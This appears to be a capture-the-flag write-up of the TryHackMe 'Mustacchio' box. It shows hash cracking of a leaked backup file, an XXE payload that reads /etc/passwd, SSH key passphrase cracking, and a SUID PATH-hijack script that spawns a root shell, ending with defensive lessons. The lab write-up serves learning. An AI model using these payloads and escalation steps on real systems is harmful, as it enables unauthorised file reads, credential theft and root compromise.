# Mustacchio - THM

October 17, 2026 · @Gh0ulH4x

| Property       | Value          |
| -------------- | -------------- |
| **Platform**   | TryHackMe      |
| **Name**       | Mustacchio     |
| **OS**         | Linux (Ubuntu) |
| **Difficulty** | Easy           |

---
## Summary

Mustacchio exposes SSH on port 22, an Apache site on port 80, and a second **nginx** site on port 8765 titled _Mustacchio | Login_. The port 80 site's front-end JS references a backup file, `users.bak`, which leaks a SHA1 password hash for the **admin** account. We crack it offline with **hashcat** against `rockyou.txt` to recover `admin:bulldog19`, which lets us authenticate to the port 8765 login panel. That panel's comment feature accepts XML and is vulnerable to **XXE**: we craft a DOCTYPE with an external entity pointing at `file:///etc/passwd` and read it back through the rendered comment, which enumerates two real interactive users, **joe** and **barry**. We pull `barry`'s SSH private key, crack its passphrase with **ssh2john**/**john** (`urieljames`), and SSH in directly as `barry` to grab `user.txt`. From there we find a SUID root binary, `/home/joe/live_log`, that shells out to `tail -f /var/log/nginx/access.log` without an absolute path. We hijack `$PATH` with a fake `tail` executable that drops a privileged bash shell, run `live_log`, and land root to grab `root.txt`.

---
## Reconnaissance

- Port Scan
```bash
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 58:1b:0c:0f:fa:cf:05:be:4c:c0:7a:f1:f1:88:61:1c (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC2WTNk2XxeSH8TaknfbKriHmaAOjRnNrbq1/zkFU46DlQRZmmrUP0uXzX6o6mfrAoB5BgoFmQQMackU8IWRHxF9YABxn0vKGhCkTLquVvGtRNJjR8u3BUdJ/wW/HFBIQKfYcM+9agllshikS1j2wn28SeovZJ807kc49MVmCx3m1OyL3sJhouWCy8IKYL38LzOyRd8GEEuj6QiC+y3WCX2Zu7lKxC2AQ7lgHPBtxpAgKY+txdCCEN1bfemgZqQvWBhAQ1qRyZ1H+jr0bs3eCjTuybZTsa8aAJHV9JAWWEYFegsdFPL7n4FRMNz5Qg0BVK2HGIDre343MutQXalAx5P
|   256 3c:fc:e8:a3:7e:03:9a:30:2c:77:e0:0a:1c:e4:52:e6 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCEPDv6sOBVGEIgy/qtZRm+nk+qjGEiWPaK/TF3QBS4iLniYOJpvIGWagvcnvUvODJ0ToNWNb+rfx6FnpNPyOA0=
|   256 9d:59:c6:c7:79:c5:54:c4:1d:aa:e4:d1:84:71:01:92 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGldKE9PtIBaggRavyOW10GTbDFCLUZrB14DN4/2VgyL
80/tcp   open  http    syn-ack ttl 62 Apache httpd 2.4.18 ((Ubuntu))
| http-methods:
|_  Supported Methods: OPTIONS GET HEAD POST
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Mustacchio | Home
8765/tcp open  http    syn-ack ttl 62 nginx 1.10.3 (Ubuntu)
|_http-title: Mustacchio | Login
| http-methods:
|_  Supported Methods: GET HEAD POST
|_http-server-header: nginx/1.10.3 (Ubuntu)
```

> **Note:** Port 80 serves the public "Mustacchio" site, port 8765 serves a separate nginx-hosted login/comment panel. The login panel on 8765 ends up being the vector for both credential leak (via front-end JS) and XXE (via its comment POST endpoint).

---
## Foothold -> Backup File Leak -> Hash Cracking

- Source Code Review — JS files

Reviewing the front-end JS on the port 80/8765 sites reveals a reference to a backup file, `users.bak`, which is still reachable and leaks the admin account's password hash:
```text
Source Code - js files 
stores users.bak # backup file
contains password for admin 

admin1868e36a6d2b17d4c2745f1659433a54d4bc5f4b
```

- Crack the hash offline
```bash
─$ hashcat -m 100 hash.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-skylake-avx512-AMD Ryzen 9 9900X 12-Core Processor, 2208/4417 MB (1024 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Early-Skip
* Not-Salted
* Not-Iterated
* Single-Hash
* Single-Salt
* Raw-Hash

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (1943 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344386
* Bytes.....: 139921513
* Keyspace..: 14344386

1868e36a6d2b17d4c2745f1659433a54d4bc5f4b:bulldog19

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 100 (SHA1)
Hash.Target......: 1868e36a6d2b17d4c2745f1659433a54d4bc5f4b
Time.Started.....: Sat Oct 17 02:30:58 2026 (0 secs)
Time.Estimated...: Sat Oct 17 02:30:58 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  3711.7 kH/s (0.26ms) @ Accel:1024 Loops:1 Thr:1 Vec:16
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 688128/14344386 (4.80%)
Rejected.........: 0/688128 (0.00%)
Restore.Point....: 684032/14344386 (4.77%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: buluketek -> blah222
Hardware.Mon.#01.: Util: 32%

Started: Sat Oct 17 02:30:56 2026
Stopped: Sat Oct 17 02:31:00 2026
```

This recovers **`admin:bulldog19`**, which authenticates to the port 8765 login panel.

---
## XXE on the Comment Feature -> User Enumeration

With the panel's POST option available, and no upload endpoint found elsewhere, we target the comment form itself: it parses attacker-supplied XML, so we craft a malicious DOCTYPE to get **RCE-adjacent file read** via XXE.

- 8765/tcp login — POST comment option available, no upload endpoint found; attack the XML comment parser directly on the frontend.
- XXE payload
```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<comment>
  <name>admin</name>
  <author>admin</author>
  <com>&xxe;</com>
</comment>
```

- Rendered comment leaks `/etc/passwd`
```text
root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin:/usr/sbin/nologin www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin backup:x:34:34:backup:/var/backups:/usr/sbin/nologin list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false systemd-bus-proxy:x:103:105:systemd Bus Proxy,,,:/run/systemd:/bin/false syslog:x:104:108::/home/syslog:/bin/false _apt:x:105:65534::/nonexistent:/bin/false lxd:x:106:65534::/var/lib/lxd/:/bin/false messagebus:x:107:111::/var/run/dbus:/bin/false uuidd:x:108:112::/run/uuidd:/bin/false dnsmasq:x:109:65534:dnsmasq,,,:/var/lib/misc:/bin/false sshd:x:110:65534::/var/run/sshd:/usr/sbin/nologin pollinate:x:111:1::/var/cache/pollinate:/bin/false joe:x:1002:1002::/home/joe:/bin/bash barry:x:1003:1003::/home/barry:/bin/bash
```

This confirms two real interactive users: **`joe`** and **`barry`** — `barry:x:1003:1003::/home/barry:/bin/bash` has a valid home directory and an interactive bash shell, making him the next target.

---
## Dead Ends / Alternative Paths

### `dontforget.bak` — troll file, no credential value

A `strings` pass over `dontforget.bak` on the target turns up only a long, deliberately pointless XML comment ("waste of time and space...") with no real secret inside it:
```bash
$ strings dontforget.bak
<?xml version="1.0" encoding="UTF-8"?>
<comment>
  <name>Joe Hamd</name>
  <author>Barry Clad</author>
  <com>his paragraph was a waste of time and space...</com>
</comment>
```

It's useful only as a sample of the comment XML schema the app expects (`<comment><name>/<author>/<com></comment>`), which we reuse to build the working XXE payload above. No credentials or further access come from this file.

---
## SSH Access as `barry`

- Pull `barry`'s SSH private key, give it read permission, and format it to a single line/correct line endings for use with `ssh2john`.
```bash
chmod 600 id_rsa
```

> **Note:** the key is passphrase-protected, so it still needs offline cracking before it's usable with `ssh`.

- Convert the key and crack the passphrase
```bash
┌──(kali㉿kali)-[~/YouTube]
└─$ ssh2john id_rsa > barry_hash.txt

└─$ john barry_hash.txt -w=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
urieljames       (id_rsa)
1g 0:00:00:00 DONE (2026-10-17 02:45) 2.439g/s 7245Kp/s 7245Kc/s 7245KC/s urielka..urielfermin
Use the "--show" option to display all of the cracked passphrases reliably
Session completed.
```

- SSH in as `barry` using the cracked key
```bash
ssh barry@<IP> -i id_rsa # -i is for key to pass along with ssh req
```

- Grab user.txt
```bash
barry@mustacchio:~$ ls
user.txt
barry@mustacchio:~$ cat user.txt
62d77a4d5f97d47c5aa38b3b2651b831
```

---
## Privilege Escalation on `joe` -> `root` via SUID `live_log` PATH Hijack

- Check for SUID binaries — find one in `joe`'s home directory
```bash
barry@mustacchio:/home/joe$ ls -la
total 28
drwxr-xr-x 2 joe  joe   4096 Jun 12  2021 .
drwxr-xr-x 4 root root  4096 Jun 12  2021 ..
-rwsr-xr-x 1 root root 16832 Jun 12  2021 live_log
barry@mustacchio:/home/joe$ file live_log
live_log: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=6c03a68094c63347aeb02281a45518964ad12abe, for GNU/Linux 3.2.0, not stripped
```

- Inspect the binary's strings for what it actually runs
```bash
barry@mustacchio:/home/joe$ strings live_log
/lib64/ld-linux-x86-64.so.2
libc.so.6
setuid
printf
system
__cxa_finalize
setgid
__libc_start_main
GLIBC_2.2.5
_ITM_deregisterTMCloneTable
__gmon_start__
_ITM_registerTMCloneTable
u+UH
[]A\A]A^A_
Live Nginx Log Reader
tail -f /var/log/nginx/access.log
:*3$"
GCC: (Ubuntu 9.3.0-17ubuntu1~20.04) 9.3.0
crtstuff.c
deregister_tm_clones
__do_global_dtors_aux
completed.8060
__do_global_dtors_aux_fini_array_entry
frame_dummy
__frame_dummy_init_array_entry
demo.c
__FRAME_END__
__init_array_end
_DYNAMIC
__init_array_start
__GNU_EH_FRAME_HDR
_GLOBAL_OFFSET_TABLE_
__libc_csu_fini
_ITM_deregisterTMCloneTable
_edata
system@@GLIBC_2.2.5
printf@@GLIBC_2.2.5
__libc_start_main@@GLIBC_2.2.5
__data_start
__gmon_start__
__dso_handle
_IO_stdin_used
__libc_csu_init
__bss_start
main
setgid@@GLIBC_2.2.5
__TMC_END__
_ITM_registerTMCloneTable
setuid@@GLIBC_2.2.5
__cxa_finalize@@GLIBC_2.2.5
.symtab
.strtab
.shstrtab
.interp
.note.gnu.property
.note.gnu.build-id
.note.ABI-tag
.gnu.hash
.dynsym
.dynstr
.gnu.version
.gnu.version_r
.rela.dyn
.rela.plt
.init
.plt.got
.plt.sec
.text
.fini
.rodata
.eh_frame_hdr
.eh_frame
.init_array
.fini_array
.dynamic
.data
.bss
.comment
```

> **Why this works:** the binary is root-owned SUID/SGID (`setuid`/`setgid` imported, `-rwsr-xr-x root root`) and shells out via `system("tail -f /var/log/nginx/access.log")` using an **unqualified command name**. Since it calls `system()` rather than an absolute path, whatever `tail` resolves to first in `$PATH` at runtime gets executed with root's privileges.

- Build a malicious `tail`, make it executable, and prepend our directory to `$PATH`
```bash
barry@mustacchio:/home/joe$ echo -e '#!/bin/bash\n/bin/bash -p' > /home/barry/tail
barry@mustacchio:/home/joe$ chmod +x /home/barry/tail
barry@mustacchio:/home/joe$ export PATH=/home/barry:$PATH
```

- Trigger the SUID binary — it calls our fake `tail` instead, dropping a root shell
```bash
barry@mustacchio:/home/joe$ ./live_log
root@mustacchio:/home/joe# whoami
root
root@mustacchio:/home/joe# id
uid=0(root) gid=0(root) groups=0(root),1003(barry)  - we are still barry but with root privileges
```

- Grab root.txt
```bash
root@mustacchio:/home/joe# cd /root
root@mustacchio:/root# ls
root.txt
root@mustacchio:/root# cat root.txt
3223581420d906c4dd1a5f9b530393a5
```

---
## Flags

|Flag|Value|
|---|---|
|**user.txt**|`62d77a4d5f97d47c5aa38b3b2651b831`|
|**root.txt**|`3223581420d906c4dd1a5f9b530393a5`|

> **Note on dynamic flags:** flag content changes between box instances/resets — the values above are from this run only.

---
## Attack Chain Summary

```text
nmap scan (22/80/8765)
        │
        ▼
Front-end JS -> users.bak backup file leak
        │        (SHA1 hash for admin)
        ▼
hashcat -m 100 vs rockyou.txt  ->  admin:bulldog19
        │
        ▼
Login to :8765 panel  ->  Comment feature (XML) is XXE-vulnerable
        │
        ▼
XXE payload (file:///etc/passwd)  ->  users joe, barry enumerated
        │
        ▼
Recover barry's id_rsa (passphrase-protected)
        │
        ▼
ssh2john + john vs rockyou.txt  ->  passphrase: urieljames
        │
        ▼
ssh barry@<IP> -i id_rsa  ->  user.txt
        │
        ▼
Find SUID root binary /home/joe/live_log
        │        (calls system("tail -f ...") with no absolute path)
        ▼
PATH hijack: fake /home/barry/tail -> /bin/bash -p
        │
        ▼
./live_log  ->  root shell  ->  root.txt
```

---
## Lessons Learned

- **Backup files are credential leaks waiting to happen.** `users.bak` sitting next to production JS handed over a crackable password hash with zero authentication required — backup/`.bak` artifacts should never ship to a web root.
- **XML input needs entity expansion disabled by default.** The comment feature's XML parser resolved external entities, turning a "leave a comment" form into an arbitrary local file read (XXE). Disabling DTDs/external entities at the parser level closes this entirely.
- **SSH key passphrases are only as strong as the wordlist they're checked against.** `urieljames` cracked instantly against `rockyou.txt`, showing that a passphrase alone isn't protection if it's guessable.
- **SUID binaries that call `system()` with unqualified command names are a direct PATH-hijack root primitive.** `live_log` trusted `$PATH` to resolve `tail`; any binary that is both SUID-root and shells out to a bare command name needs an absolute path (or needs the SUID bit removed entirely).

---
## Appendix A — Credentials and Hashes

|Account|Secret|Notes|
|---|---|---|
|admin|`1868e36a6d2b17d4c2745f1659433a54d4bc5f4b` → `bulldog19`|SHA1 hash leaked via `users.bak`, cracked with hashcat `-m 100` vs rockyou.txt|
|barry (SSH key passphrase)|`urieljames`|Cracked from `id_rsa` via `ssh2john` + `john` vs rockyou.txt|
|user.txt (barry)|`62d77a4d5f97d47c5aa38b3b2651b831`||
|root.txt|`3223581420d906c4dd1a5f9b530393a5`||

---
## Appendix B — Artifacts

|Artifact|Description|
|---|---|
|XXE comment payload|XML DOCTYPE with external entity `xxe` pointing at `file:///etc/passwd`, submitted through the :8765 comment form to read local files|
|`/home/barry/tail`|One-line bash script (`#!/bin/bash\n/bin/bash -p`) placed ahead of the real `tail` in `$PATH` to hijack the SUID `live_log` binary and spawn a root shell|

---

_Writeup by **Gh0ulH4x** — Mustacchio (TryHackMe, Easy)._
